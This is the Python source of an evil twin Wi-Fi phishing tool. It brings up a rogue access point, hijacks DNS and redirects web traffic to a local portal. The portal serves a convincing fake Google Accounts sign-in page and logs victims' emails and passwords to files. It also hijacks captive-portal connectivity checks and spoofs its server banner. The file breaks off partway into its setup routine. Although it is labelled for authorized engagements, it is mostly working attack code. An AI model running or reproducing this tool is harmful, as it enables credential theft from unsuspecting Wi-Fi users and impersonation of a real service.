#!/usr/bin/env python3
"""
wifiphisher (update-proof) — adaptive evil twin portal.
Authorized engagements only.

  sudo python3 wifiphisher.py [--iface wlan0] [--keep] [--show-creds] [--yes]

Design goals for surviving system updates:
  * Never stop systemd-resolved or rewrite /etc/resolv.conf.
    dnsmasq uses bind-dynamic + except-interface=lo, so it coexists with
    the stub listener on 127.0.0.53.
  * Detect nft vs iptables backend and emit native rules for whichever
    is active. Rules are tagged with a comment for safe, idempotent cleanup.
  * Set the wireless interface to type __ap *before* hostapd starts so
    nl80211 does not refuse to enter AP mode.
  * Disable NetworkManager's built-in dnsmasq DHCP via a drop-in in
    /etc/NetworkManager/dnsmasq-shared.d/ so it never fights our DHCP.
  * Supervise hostapd/dnsmasq via systemd transient units with
    Restart=always; the Python process only runs the HTTP portal.
  * Cleanup is idempotent: rules removed by tag, files checked first,
    transient units stopped by name.
"""
import argparse, atexit, os, re, shutil, signal, socket, subprocess, sys, threading, time
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

# ---------------------------------------------------------------- colors
C = {"g": "\033[92m", "y": "\033[93m", "r": "\033[91m", "b": "\033[94m",
     "c": "\033[96m", "0": "\033[0m", "bold": "\033[1m"}
def _w(s, k): return C[k] + s + C["0"]
def g(s): return _w(s, "g")
def y(s): return _w(s, "y")
def r(s): return _w(s, "r")
def c(s): return _w(s, "c")
def b(s): return _w(s, "bold")

def banner():
    os.system("clear")
    print(b(r("""
██╗    ██╗██╗███████╗██╗
██║    ██║██║██╔════╝██║
██║ █╗ ██║██║█████╗  ██║
██║███╗██║██║██╔══╝  ██║
╚███╔███╔╝██║██║     ██║
 ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝""")))
    print(c("      ══════ evil twin portal (update-proof) ══════\n"))

def ok(m):   print(f"  {g('[+]')} {m}")
def info(m): print(f"  {c('[*]')} {m}")
def warn(m): print(f"  {y('[!]')} {m}")
def err(m):  print(f"  {r('[✗]')} {m}")
def line():  print("  " + c("─" * 62))
def pause(): input(f"\n  {y('Press Enter to continue...')}")

# ---------------------------------------------------------------- constants
BASE_DIR   = os.path.join(os.getcwd(), "wifiphisher_captures")
TMP        = "/tmp/wiphish"
NM_UNMANAGED_CONF = "/etc/NetworkManager/conf.d/99-wifiphisher.conf"
NM_DNSMASQ_DROPIN = "/etc/NetworkManager/dnsmasq-shared.d/99-wifiphisher.conf"
SUBNET     = "192.168.87"
GW_IP      = f"{SUBNET}.1"
CHANNEL    = "6"
TAG        = "wifiphisher"   # comment tag used for firewall rule cleanup
HAPD_UNIT  = "wiphish-hostapd.service"
DNSM_UNIT  = "wiphish-dnsmasq.service"

REQUIRED_TOOLS = {
    "hostapd":  "hostapd",
    "dnsmasq":  "dnsmasq",
    "iw":       "iw",
    "rfkill":   "rfkill",
    "ip":       "iproute2",
    "systemctl":"systemd",
}

STATE = {
    "iface": None, "uplink": None, "essid": None, "channel": CHANNEL,
    "server": None,
    "fw_backend": None,          # "nft" or "iptables"
    "ipt_ledger": [],            # legacy fallback
    "nft_table": "wiphish",
    "sysctl_saved": {},
    "nm_unmanaged_written": False,
    "nm_dnsmasq_dropin_written": False,
    "units_started": [],         # transient systemd units to stop
    "cleanup_done": False, "lock": threading.Lock(),
}

# ---------------------------------------------------------------- shell
def sh(cmd, timeout=20, env=None):
    try:
        return subprocess.run(cmd, shell=isinstance(cmd, str),
                              capture_output=True, text=True,
                              timeout=timeout, env=env)
    except subprocess.TimeoutExpired:
        class R: returncode=-1; stdout=""; stderr="timeout"
        return R()

def have(tool): return shutil.which(tool) is not None

def tail(log, n=30):
    for l in sh(f"tail -n {n} {log}").stdout.splitlines():
        print("      " + y(l))

# ---------------------------------------------------------------- package install
def apt_install(pkgs, yes=False):
    pkgs = [p for p in pkgs if p]
    if not pkgs: return True
    info(f"installing missing packages: {', '.join(pkgs)}")
    env = dict(os.environ, DEBIAN_FRONTEND="noninteractive")
    if not yes:
        ans = input(f"  {c('[?]')} Run apt-get install -y {' '.join(pkgs)} ? [Y/n]: ").strip().lower()
        if ans and not ans.startswith("y"): return False
    sh("apt-get update -qq", timeout=180, env=env)
    r = sh(["apt-get", "install", "-y"] + pkgs, timeout=600, env=env)
    if r.returncode != 0:
        err("apt install failed:")
        for l in (r.stderr or r.stdout).splitlines()[-12:]:
            print("      " + y(l))
        return False
    return True

def ensure_tools(yes=False):
    missing = [pkg for tool, pkg in REQUIRED_TOOLS.items() if not have(tool)]
    if missing and not apt_install(missing, yes=yes):
        die("cannot proceed without required tools")
    ok("required tools present")

# ---------------------------------------------------------------- netstack / interface
def service_active(name):
    r = sh(["systemctl", "is-active", name])
    return r.stdout.strip() == "active"

def list_wifi_ifaces():
    return re.findall(r"Interface (\S+)", sh(["iw", "dev"]).stdout)

def iface_caps():
    out = sh(["iw", "list"]).stdout
    return {"ap": "* AP" in out, "monitor": "* monitor" in out}

def iface_mode(iface):
    for line in sh(f"iw dev {iface} info").stdout.splitlines():
        if "type" in line:
            return line.split()[-1]
    return "unknown"

def detect_ap_iface(prefer):
    cands = list_wifi_ifaces()
    if prefer:
        if prefer not in cands: die(f"interface {prefer} not found (have {cands})")
        return prefer
    if not cands: die("no wireless interface found")
    cands.sort(key=lambda n: (not n.startswith("wlan"), n))
    return cands[0]

def detect_uplink(ap_iface):
    for line in sh("ip route show default").stdout.strip().splitlines():
        p = line.split()
        if "dev" in p:
            d = p[p.index("dev") + 1]
            if d != ap_iface: return d
    return None

def detect_netstack():
    if have("nmcli") and service_active("NetworkManager"): return "networkmanager"
    if service_active("systemd-networkd"): return "systemd-networkd"
    if service_active("connman"): return "connman"
    return "unknown"

def set_managed(iface):
    sh(["ip", "link", "set", iface, "down"])
    sh(f"iw dev {iface} set type managed")
    sh(["ip", "link", "set", iface, "up"])

def set_ap_type(iface):
    """Set __ap type while DOWN so hostapd can bring it up cleanly."""
    sh(["ip", "link", "set", iface, "down"])
    r = sh(f"iw dev {iface} set type __ap")
    if r.returncode != 0:
        # older drivers may not accept __ap; hostapd will set it via nl80211
        warn(f"iw set type __ap failed: {r.stderr.strip() or 'unknown'}")
    return True

def assign_ip(iface):
    sh(["ip", "addr", "flush", "dev", iface])
    sh(["ip", "addr", "add", f"{GW_IP}/24", "dev", iface])
    # note: do NOT bring the link up here; hostapd brings it up in AP mode
    out = sh(["ip", "-4", "addr", "show", iface]).stdout
    return GW_IP in out

def unmanage(iface):
    stack = detect_netstack()
    info(f"network stack: {stack}")
    if stack == "networkmanager":
        try:
            os.makedirs(os.path.dirname(NM_UNMANAGED_CONF), exist_ok=True)
            with open(NM_UNMANAGED_CONF, "w") as f:
                f.write(f"[keyfile]\nunmanaged-devices=interface-name:{iface}\n")
            STATE["nm_unmanaged_written"] = True
            sh("systemctl reload NetworkManager")
            sh(f"nmcli dev disconnect iface {iface} 2>/dev/null || true")
        except Exception as e:
            warn(f"NetworkManager unmanage failed: {e}")
    elif stack == "systemd-networkd":
        dropin = f"/run/systemd/network/99-wifiphisher-{iface}.network"
        try:
            os.makedirs(os.path.dirname(dropin), exist_ok=True)
            with open(dropin, "w") as f:
                f.write(f"[Match]\nName={iface}\n\n[Link]\nUnmanaged=yes\n")
            sh("systemctl restart systemd-networkd")
        except Exception as e:
            warn(f"systemd-networkd unmanage failed: {e}")
    elif stack == "connman":
        sh("connmanctl disable wifi 2>/dev/null || true")
    sh(f"ifdown {iface} 2>/dev/null || true")

def disable_nm_builtin_dnsmasq():
    """
    NM's shared-mode dnsmasq grabs :67 on the AP interface and fights ours.
    port=0 disables DNS; no-dhcp-interface= disables DHCP. Drop-in persists
    across updates (NM reads all files in dnsmasq-shared.d on start).
    """
    try:
        os.makedirs(os.path.dirname(NM_DNSMASQ_DROPIN), exist_ok=True)
        with open(NM_DNSMASQ_DROPIN, "w") as f:
            f.write("port=0\nno-dhcp-interface=\n")
        STATE["nm_dnsmasq_dropin_written"] = True
        sh("systemctl reload NetworkManager 2>/dev/null || true")
        return True
    except Exception as e:
        warn(f"could not write NM dnsmasq drop-in: {e}")
        return False

# ---------------------------------------------------------------- firewall
def detect_fw_backend():
    """Prefer nft if it is present and can list tables; else iptables."""
    if have("nft"):
        r = sh(["nft", "list", "tables"], timeout=5)
        if r.returncode == 0:
            return "nft"
    if have("iptables"):
        return "iptables"
    die("no firewall tool (nft/iptables) found")

def nft(cmd, timeout=10):
    return sh(["nft"] + cmd, timeout=timeout)

def install_firewall_nft(iface, uplink):
    tbl = STATE["nft_table"]
    # clean any stale table from a previous crash
    nft(["delete", "table", "inet", tbl])
    nft(["add", "table", "inet", tbl])
    # NAT chain for PREROUTING redirects
    nft(["add", "chain", "inet", tbl, "prerouting",
         "{", "type", "nat", "hook", "prerouting", "priority", "-100", ";", "}"])
    nft(["add", "rule", "inet", tbl, "prerouting",
         "iif", iface, "tcp", "dport", "80", "redirect", "to", ":80",
         "comment", f'"{TAG}"'])
    nft(["add", "rule", "inet", tbl, "prerouting",
         "iif", iface, "tcp", "dport", "443", "redirect", "to", ":80",
         "comment", f'"{TAG}"'])
    nft(["add", "rule", "inet", tbl, "prerouting",
         "iif", iface, "udp", "dport", "53", "redirect", "to", ":53",
         "comment", f'"{TAG}"'])
    # POSTROUTING masquerade through uplink
    if uplink and uplink != iface:
        nft(["add", "chain", "inet", tbl, "postrouting",
             "{", "type", "nat", "hook", "postrouting", "priority", "100", ";", "}"])
        nft(["add", "rule", "inet", tbl, "postrouting",
             "oif", uplink, "masquerade", "comment", f'"{TAG}"'])
    # filter chain: allow our services, block forwarding by default
    nft(["add", "chain", "inet", tbl, "input",
         "{", "type", "filter", "hook", "input", "priority", "0", ";", "}"])
    for sport in ("67", "68"):
        nft(["add", "rule", "inet", tbl, "input",
             "iif", iface, "udp", "sport", sport, "accept", "comment", f'"{TAG}"'])
        nft(["add", "rule", "inet", tbl, "input",
             "iif", iface, "udp", "dport", sport, "accept", "comment", f'"{TAG}"'])
    nft(["add", "rule", "inet", tbl, "input",
         "iif", iface, "tcp", "dport", "{", "80,", "443", "}", "accept",
         "comment", f'"{TAG}"'])
    nft(["add", "rule", "inet", tbl, "input",
         "iif", iface, "udp", "dport", "53", "accept", "comment", f'"{TAG}"'])
    # forwarding: drop everything from AP by default
    nft(["add", "chain", "inet", tbl, "forward",
         "{", "type", "filter", "hook", "forward", "priority", "0", ";", "}"])
    nft(["add", "rule", "inet", tbl, "forward",
         "iif", iface, "drop", "comment", f'"{TAG}"'])
    if uplink and uplink != iface:
        # allow established/related back so NAT works for the portal itself
        nft(["add", "rule", "inet", tbl, "forward",
             "ct", "state", "related,established", "accept", "comment", f'"{TAG}"'])

def install_firewall_iptables(iface, uplink):
    def add(table, chain, args):
        argv = ["iptables", "-t", table, "-I", chain] + args + ["-m", "comment", "--comment", TAG]
        r = sh(argv)
        if r.returncode == 0:
            STATE["ipt_ledger"].append(argv)
        else:
            warn(f"iptables failed: {' '.join(argv)} :: {r.stderr.strip()}")
    for port in ("80", "443"):
        add("nat", "PREROUTING",
            ["-i", iface, "-p", "tcp", "--dport", port,
             "-j", "REDIRECT", "--to-ports", "80"])
    add("nat", "PREROUTING",
        ["-i", iface, "-p", "udp", "--dport", "53",
         "-j", "REDIRECT", "--to-ports", "53"])
    add("filter", "INPUT", ["-i", iface, "-p", "udp", "--dport", "67", "-j", "ACCEPT"])
    add("filter", "INPUT", ["-i", iface, "-p", "udp", "--dport", "68", "-j", "ACCEPT"])
    add("filter", "INPUT", ["-i", iface, "-p", "tcp", "--dport", "80", "-j", "ACCEPT"])
    add("filter", "INPUT", ["-i", iface, "-p", "tcp", "--dport", "443", "-j", "ACCEPT"])
    add("filter", "INPUT", ["-i", iface, "-p", "udp", "--dport", "53", "-j", "ACCEPT"])
    add("filter", "FORWARD", ["-i", iface, "-j", "DROP"])
    if uplink and uplink != iface:
        add("nat", "POSTROUTING", ["-o", uplink, "-j", "MASQUERADE"])
        add("filter", "FORWARD",
            ["-i", iface, "-o", uplink, "-m", "state",
             "--state", "RELATED,ESTABLISHED", "-j", "ACCEPT"])
        add("filter", "FORWARD",
            ["-i", uplink, "-o", iface, "-m", "state",
             "--state", "RELATED,ESTABLISHED", "-j", "ACCEPT"])

def save_sysctl(key):
    if key in STATE["sysctl_saved"]: return
    r = sh(["sysctl", "-n", key])
    if r.returncode == 0:
        STATE["sysctl_saved"][key] = r.stdout.strip()

def install_firewall(iface, uplink):
    STATE["fw_backend"] = detect_fw_backend()
    info(f"firewall backend: {STATE['fw_backend']}")
    save_sysctl("net.ipv4.ip_forward")
    sh("sysctl -w net.ipv4.ip_forward=1")
    if STATE["fw_backend"] == "nft":
        install_firewall_nft(iface, uplink)
    else:
        install_firewall_iptables(iface, uplink)
    ok("firewall + forwarding applied")

# ---------------------------------------------------------------- configs
def write_configs(iface, essid, channel):
    os.makedirs(TMP, mode=0o700, exist_ok=True)
    hconf = os.path.join(TMP, "hostapd.conf")
    dconf = os.path.join(TMP, "dnsmasq.conf")
    hlog  = os.path.join(TMP, "hostapd.log")
    dlog  = os.path.join(TMP, "dnsmasq.log")
    for f in (hlog, dlog): open(f, "wb").close()

    with open(hconf, "w") as f:
        f.write(
            f"interface={iface}\n"
            f"driver=nl80211\n"
            f"ssid={essid}\n"
            f"hw_mode=g\n"
            f"channel={channel}\n"
            f"auth_algs=1\n"
            f"wmm_enabled=1\n"
            f"ieee80211n=1\n"
            f"ignore_broadcast_ssid=0\n"
            f"ctrl_interface=/run/hostapd\n"
            f"ctrl_interface_group=0\n"
        )
    with open(dconf, "w") as f:
        f.write(
            f"interface={iface}\n"
            # bind-dynamic + except-interface=lo lets dnsmasq coexist with
            # systemd-resolved's 127.0.0.53 stub without us touching the
            # system's DNS configuration at all.
            f"bind-dynamic\n"
            f"except-interface=lo\n"
            f"dhcp-range={SUBNET}.10,{SUBNET}.200,255.255.255.0,12h\n"
            f"dhcp-option=option:router,{GW_IP}\n"
            f"dhcp-option=option:dns-server,{GW_IP}\n"
            f"address=/#/{GW_IP}\n"
            f"no-resolv\n"
            f"no-hosts\n"
            f"leasefile-ro\n"
            f"log-queries\n"
            f"log-dhcp\n"
            f"log-facility={dlog}\n"
        )
    return hconf, dconf, hlog, dlog

def validate_confs(hconf, dconf):
    info("validating configs...")
    r = sh(["dnsmasq", "--test", "-C", dconf], timeout=5)
    if "syntax check OK" not in (r.stdout + r.stderr) and r.returncode != 0:
        err(f"dnsmasq config invalid: {(r.stderr or r.stdout).strip()}")
        return False
    p = subprocess.Popen(["hostapd", hconf], stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    time.sleep(3)
    if p.poll() is not None:
        out = p.stdout.read().decode(errors="replace")
        err("hostapd config failed:")
        for l in out.splitlines()[-12:]: print("      " + y(l))
        return False
    p.terminate()
    try: p.wait(timeout=3)
    except Exception: p.kill()
    time.sleep(2)
    ok("configs valid")
    return True

# ---------------------------------------------------------------- systemd transient units
def start_transient_unit(name, exec_start, after=None, binds_to=None):
    """
    Start a transient systemd unit with Restart=always so hostapd/dnsmasq
    self-heal without us running a watcher thread. Survives updates because
    it relies only on the systemd unit API, not on service internals.
    """
    args = ["systemd-run", "--unit", name, "--property", "Restart=always",
            "--property", "RestartSec=2", "--property", "Type=simple"]
    if after:    args += ["--property", f"After={after}"]
    if binds_to: args += ["--property", f"BindsTo={binds_to}"]
    args += ["--"] + exec_start
    r = sh(args, timeout=15)
    if r.returncode != 0:
        # fall back to plain Popen if systemd-run unavailable (containers etc.)
        warn(f"systemd-run {name} failed: {r.stderr.strip()}")
        return None
    STATE["units_started"].append(name)
    return name

def stop_transient_unit(name):
    sh(["systemctl", "stop", name], timeout=10)

# ---------------------------------------------------------------- HTTP portal
CONNECTED = set()

GOOGLE_G_SVG = '''<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 48 48" width="48" height="48">
<path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/>
<path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/>
<path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/>
<path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/>
</svg>'''

PAGE = """<!DOCTYPE html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>Sign in - Google Accounts</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}html,body{height:100%}
  body{font-family:'Google Sans','Roboto',-apple-system,BlinkMacSystemFont,Arial,sans-serif;background:#fff;color:#202124;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:24px;min-height:100vh}
  .card{width:100%;max-width:448px;padding:48px 40px 36px;border:1px solid #dadce0;border-radius:8px;background:#fff;text-align:center}
  .logo{display:flex;justify-content:center;margin-bottom:16px}.logo svg{width:48px;height:48px;display:block}
  h1{font-size:24px;font-weight:400;line-height:1.33;margin-bottom:8px}
  .sub{font-size:16px;font-weight:400;line-height:1.5;margin-bottom:32px;color:#202124}.sub b{font-weight:500}
  form{text-align:left}.field{position:relative;margin-bottom:16px}
  .field input{width:100%;height:56px;padding:13px 15px;font-size:16px;font-family:inherit;color:#202124;background:transparent;border:1px solid #dadce0;border-radius:4px;outline:none;transition:border-color .15s}
  .field input:hover{border-color:#202124}.field input:focus{border-color:#1a73e8;border-width:2px;padding:12px 14px}
  .field input::placeholder{color:transparent}
  .field label{position:absolute;left:12px;top:50%;transform:translateY(-50%);padding:0 4px;background:#fff;color:#5f6368;font-size:16px;pointer-events:none;transition:top .15s,font-size .15s,color .15s}
  .field input:focus + label,.field input:not(:placeholder-shown) + label{top:0;font-size:12px}
  .field input:focus + label{color:#1a73e8}
  .check{display:flex;align-items:flex-start;gap:16px;margin:24px 0 32px;font-size:14px;line-height:1.5;color:#202124}
  .check input{appearance:none;-webkit-appearance:none;width:18px;height:18px;margin-top:1px;flex-shrink:0;border:2px solid #5f6368;border-radius:2px;cursor:pointer;position:relative;background:#fff}
  .check input:checked{background:#1a73e8;border-color:#1a73e8}
  .check input:checked::after{content:'';position:absolute;left:4px;top:0px;width:5px;height:10px;border:solid #fff;border-width:0 2px 2px 0;transform:rotate(45deg)}
  .check label{cursor:pointer;user-select:none}.check a{color:#1a73e8;text-decoration:none;font-weight:500}
  .check a:hover{text-decoration:underline}
  .actions{display:flex;align-items:center;justify-content:space-between;margin-top:8px}
  .btn-link{color:#1a73e8;font-size:14px;font-weight:500;text-decoration:none;padding:8px;border-radius:4px;background:none;border:none;cursor:pointer;font-family:inherit}
  .btn-link:hover{background:#f6fafe}
  .btn-primary{background:#1a73e8;color:#fff;border:none;border-radius:4px;padding:0 24px;height:36px;min-width:88px;font-family:inherit;font-size:14px;font-weight:500;letter-spacing:.25px;cursor:pointer;transition:background .15s,box-shadow .15s}
  .btn-primary:hover{background:#1b66c9;box-shadow:0 1px 2px rgba(60,64,67,.3),0 1px 3px 1px rgba(60,64,67,.15)}
  .btn-primary:active{background:#185abc}
  .footer{display:flex;justify-content:space-between;align-items:center;width:100%;max-width:448px;margin-top:24px;padding:0 8px;font-size:12px;color:#5f6368}
  .footer select{font-family:inherit;font-size:12px;color:#5f6368;border:none;background:none;cursor:pointer;padding:8px}
  .footer .links{display:flex;gap:16px}.footer a{color:#5f6368;text-decoration:none;padding:8px}
  .footer a:hover{color:#202124}
  @media (max-width:480px){body{padding:0;justify-content:flex-start}.card{border:none;padding:24px;border-radius:0;min-height:100vh;max-width:100%}.footer{display:none}}
</style></head><body>
<div class="card">
  <div class="logo">__GOOGLE_G__</div>
  <h1>Sign in</h1>
  <p class="sub">to continue to <b>{ESSID}</b></p>
  <form method="POST" action="/login" onsubmit="return chk()">
    <div class="field"><input id="u" name="email" type="email" placeholder=" " autocomplete="username" required autofocus><label for="u">Email or phone</label></div>
    <div class="field"><input id="p" name="password" type="password" placeholder=" " autocomplete="current-password" required><label for="p">Enter your password</label></div>
    <div class="check"><input type="checkbox" id="t"><label for="t">I agree to the <a href="/terms" target="_blank">Terms of Use</a> and the network acceptable use policy.</label></div>
    <div class="actions"><a href="#" class="btn-link" onclick="alert('Please contact the network administrator.'); return false;">Forgot password?</a><button type="submit" class="btn-primary">Next</button></div>
  </form>
</div>
<div class="footer"><select aria-label="Language"><option>English (United States)</option><option>English (United Kingdom)</option></select>
<div class="links"><a href="/terms">Terms</a><a href="/privacy">Privacy</a></div></div>
<script>function chk(){var t=document.getElementById('t');if(!t.checked){alert('Please accept the Terms of Use.');t.focus();return false;}return true;}</script>
</body></html>"""

TERMS = """<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><title>Terms of Use</title><style>body{font-family:'Google Sans','Roboto',Arial,sans-serif;background:#fff;color:#202124;max-width:680px;margin:0 auto;padding:48px 24px;line-height:1.6;font-size:14px}h1{font-size:24px;font-weight:400;margin-bottom:24px}p{margin-bottom:16px;color:#3c4043}a{color:#1a73e8;text-decoration:none}a:hover{text-decoration:underline}.back{display:inline-block;margin-bottom:24px;font-size:14px}</style></head><body>
<a href="/" class="back">&larr; Back to sign in</a><h1>Network Access &mdash; Terms of Use</h1>
<p>Access to this network is provided for purposeful work only.</p><p>Session duration is limited. The operator of this network reserves all rights.</p>
<p>By using this network you agree not to misuse the service, attempt to bypass authentication, or engage in any activity that violates applicable law.</p></body></html>"""

PRIVACY = """<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><title>Privacy Policy</title><style>body{font-family:'Google Sans','Roboto',Arial,sans-serif;background:#fff;color:#202124;max-width:680px;margin:0 auto;padding:48px 24px;line-height:1.6;font-size:14px}h1{font-size:24px;font-weight:400;margin-bottom:24px}p{margin-bottom:16px;color:#3c4043}a{color:#1a73e8;text-decoration:none}a:hover{text-decoration:underline}.back{display:inline-block;margin-bottom:24px;font-size:14px}</style></head><body>
<a href="/" class="back">&larr; Back to sign in</a><h1>Privacy Policy</h1>
<p>We do not sell or share your personal information.</p><p>Session data may be logged for security and operational purposes only.</p></body></html>"""

CONNECTING = """<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><title>Signing in&hellip;</title><style>*{box-sizing:border-box;margin:0;padding:0}body{font-family:'Google Sans','Roboto',Arial,sans-serif;background:#fff;color:#202124;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;gap:24px;padding:24px;text-align:center}.spinner{width:48px;height:48px;border:4px solid #e8eaed;border-top-color:#1a73e8;border-radius:50%;animation:spin .9s linear infinite}@keyframes spin{to{transform:rotate(360deg)}}h1{font-size:22px;font-weight:400;color:#202124}p{font-size:14px;color:#5f6368;max-width:320px;line-height:1.5}</style></head><body>
<div class="spinner"></div><h1>Signing in&hellip;</h1><p>Configuring your session and applying network policy</p></body></html>"""

class PortalHandler(BaseHTTPRequestHandler):
    server_version = "nginx/1.24.0"
    def log_message(self, *a): pass
    def _send(self, body, ctype="text/html; charset=utf-8", code=200):
        data = body.encode() if isinstance(body, str) else body
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        try: self.wfile.write(data)
        except Exception: pass
    def _redirect(self):
        self.send_response(302)
        self.send_header("Location", f"http://{GW_IP}/")
        self.send_header("Content-Length", "0")
        self.end_headers()
    PROBES = {"/generate_204","/gen_204","/hotspot-detect.html","/library/test/success.html",
              "/ncsi.txt","/connecttest.txt","/redirect","/canonical.html","/success.txt",
              "/connectivity-check.html","/kindle-dictionary","/connect","/mobile/status.php"}
    def do_GET(self):
        p = urlparse(self.path).path
        if p in self.PROBES: return self._redirect()
        if p == "/favicon.ico": return self._send(GOOGLE_G_SVG.encode(), "image/svg+xml")
        if p == "/terms": return self._send(TERMS)
        if p == "/privacy": return self._send(PRIVACY)
        if p in ("/", "/index.html", "/login.html"):
            ip = self.client_address[0]
            if ip in CONNECTED and "retry" not in self.path:
                return self._send(CONNECTING)
            return self._send(PAGE.replace("{ESSID}", STATE["essid"] or "WiFi").replace("__GOOGLE_G__", GOOGLE_G_SVG))
        return self._redirect()
    def do_POST(self):
        if urlparse(self.path).path != "/login": return self._redirect()
        n = int(self.headers.get("Content-Length", 0))
        f = parse_qs(self.rfile.read(n).decode(errors="replace"))
        user = f.get("email", [""])[0]; pw = f.get("password", [""])[0]
        ip = self.client_address[0]; ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        ua = self.headers.get("User-Agent", "")
        folder = os.path.join(BASE_DIR, (STATE["essid"] or "unknown").replace(" ", "_"))
        os.makedirs(folder, mode=0o700, exist_ok=True)
        try: os.chmod(folder, 0o700)
        except Exception: pass
        creds = os.path.join(folder, "creds.log")
        fd = os.open(creds, os.O_WRONLY | os.O_CREAT | os.O_APPEND, 0o600)
        with os.fdopen(fd, "a") as fh:
            fh.write(f"[{ts}] ip={ip} ua={ua} user={user!r} pass={pw!r}\n")
        latest = os.path.join(folder, "latest.txt")
        fd = os.open(latest, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        with os.fdopen(fd, "w") as fh:
            fh.write(f"time:     {ts}\nip:       {ip}\nuser:     {user}\npassword: {pw}\n")
        if ARGS.show_creds:
            print(f"\n  {g('╔══ CAPTURED ═══════════════════════════════════╗')}")
            print(f"  {g('║')} user: {b(user):<47} {g('║')}")
            print(f"  {g('║')} pass: {b(pw):<47} {g('║')}")
            print(f"  {g('║')} ip:   {ip:<46} {g('║')}")
            print(f"  {g('╚═══════════════════════════════════════════════╝')}")
        else:
            print(f"\n  {g('[+]')} credential captured from {ip} → {creds}")
        CONNECTED.add(ip)
        self._send(CONNECTING)

# ---------------------------------------------------------------- cleanup (idempotent)
def _stop_server():
    s = STATE["server"]
    if s:
        try: s.shutdown(); s.server_close()
        except Exception: pass
        STATE["server"] = None

def _stop_units():
    for u in STATE["units_started"]:
        stop_transient_unit(u)
    STATE["units_started"].clear()
    # belt and suspenders: stop by known names in case of crash-restart
    for u in (HAPD_UNIT, DNSM_UNIT):
        sh(["systemctl", "stop", u], timeout=5)

def _remove_firewall_nft():
    if STATE["fw_backend"] == "nft":
        nft(["delete", "table", "inet", STATE["nft_table"]])
    elif have("nft"):
        # also clear a stale nft table from a previous crash
        nft(["delete", "table", "inet", STATE["nft_table"]])

def _remove_firewall_iptables():
    if not have("iptables"): return
    for argv in STATE["ipt_ledger"]:
        args = argv[:]
        for i, a in enumerate(args):
            if a in ("-I", "-A"): args[i] = "-D"; break
        sh(args)
    STATE["ipt_ledger"].clear()

def _restore_sysctls():
    for k, v in STATE["sysctl_saved"].items():
        sh(["sysctl", "-w", f"{k}={v}"])

def _restore_iface():
    if not STATE["iface"]: return
    if not os.path.exists(f"/sys/class/net/{STATE['iface']}"): return
    set_managed(STATE["iface"])
    sh(["ip", "addr", "flush", "dev", STATE["iface"]])

def _restore_nm():
    if STATE["nm_unmanaged_written"]:
        try: os.remove(NM_UNMANAGED_CONF)
        except Exception: pass
        STATE["nm_unmanaged_written"] = False
        sh("systemctl reload NetworkManager 2>/dev/null || true")
    if STATE["nm_dnsmasq_dropin_written"]:
        try: os.remove(NM_DNSMASQ_DROPIN)
        except Exception: pass
        STATE["nm_dnsmasq_dropin_written"] = False
        sh("systemctl reload NetworkManager 2>/dev/null || true")
    # /run drop-in for systemd-networkd
    try:
        for f in os.listdir("/run/systemd/network"):
            if f.startswith("99-wifiphisher-"):
                os.remove(os.path.join("/run/systemd/network", f))
        sh("systemctl restart systemd-networkd 2>/dev/null || true")
    except Exception:
        pass

def _cleanup_tmp(keep):
    if not os.path.isdir(TMP): return
    if keep:
        info(f"--keep passed; leaving {TMP}")
        return
    try: shutil.rmtree(TMP, ignore_errors=True)
    except Exception: pass

def cleanup(keep=False):
    with STATE["lock"]:
        if STATE["cleanup_done"]: return
        STATE["cleanup_done"] = True
    info("cleanup: stopping portal, restoring network...")
    _stop_server()
    _stop_units()
    _remove_firewall_nft()
    _remove_firewall_iptables()
    _restore_sysctls()
    _restore_iface()
    _restore_nm()
    _cleanup_tmp(keep)
    ok("cleanup complete")

def _on_sig(s, f):
    cleanup()
    banner(); print(g("  goodbye.\n")); sys.exit(0)

def die(msg, code=1):
    err(msg); cleanup(); sys.exit(code)

# ---------------------------------------------------------------- preflight
def preflight(iface, yes=False):
    info("preflight...")
    if os.geteuid() != 0: die("must run as root")
    ensure_tools(yes=yes)
    if not os.path.exists(f"/sys/class/net/{iface}"):
        die(f"interface {iface} not found")
    caps = iface_caps()
    if not caps["ap"]: die(f"driver lacks AP mode on {iface}")
    ok(f"{iface}: AP" + (" + monitor" if caps["monitor"] else ""))

    if have("rfkill"): sh("rfkill unblock all")
    for k in ("net.ipv4.ip_forward",):
        save_sysctl(k)

    up = detect_uplink(iface)
    STATE["uplink"] = up
    if up: ok(f"uplink: {b(up)}")
    else:  warn("no uplink (offline portal mode)")

    ok(f"root · {iface} ({iface_mode(iface)})")

# ---------------------------------------------------------------- establish
def establish(iface):
    banner()
    print(b(g("  ── ESTABLISH PORTAL ──\n")))
